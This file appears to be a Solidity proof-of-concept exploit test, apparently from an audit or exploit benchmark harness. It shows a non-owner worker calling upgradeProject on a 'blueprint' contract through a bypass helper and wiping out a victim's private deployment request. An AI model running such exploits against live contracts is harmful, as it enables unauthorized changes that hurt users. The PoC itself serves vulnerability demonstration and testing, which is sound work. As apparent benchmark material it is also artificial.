// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_348_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = vm.addr(0xB0B);
        address worker = vm.addr(0xC0FFEE);
        _victim(victim);
        _attacker(worker);

        bytes32 pid = bytes32(uint256(0x123456));

        vm.prank(victim);
        blueprint.createProjectIDAndPrivateDeploymentRequest(
            pid,
            "base64Proposal",
            worker,
            "https://server.example"
        );

        (address solverBefore, bytes32 proposalBefore, bytes32[] memory idsBefore) =
            blueprint.getProjectInfo(pid);
        solverBefore;
        proposalBefore;
        assertEq(idsBefore.length, 1, "setup: private deployment request missing");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("privateWorkerUpgradeProject", address(blueprint), data);
        assertTrue(ok, "non-owner upgradeProject call failed");

        vm.prank(worker);
        blueprint.upgradeProject(pid);

        (, , bytes32[] memory idsAfter) = blueprint.getProjectInfo(pid);
        assertEq(idsAfter.length, 0, "project deployment request was not invalidated");
    }
}
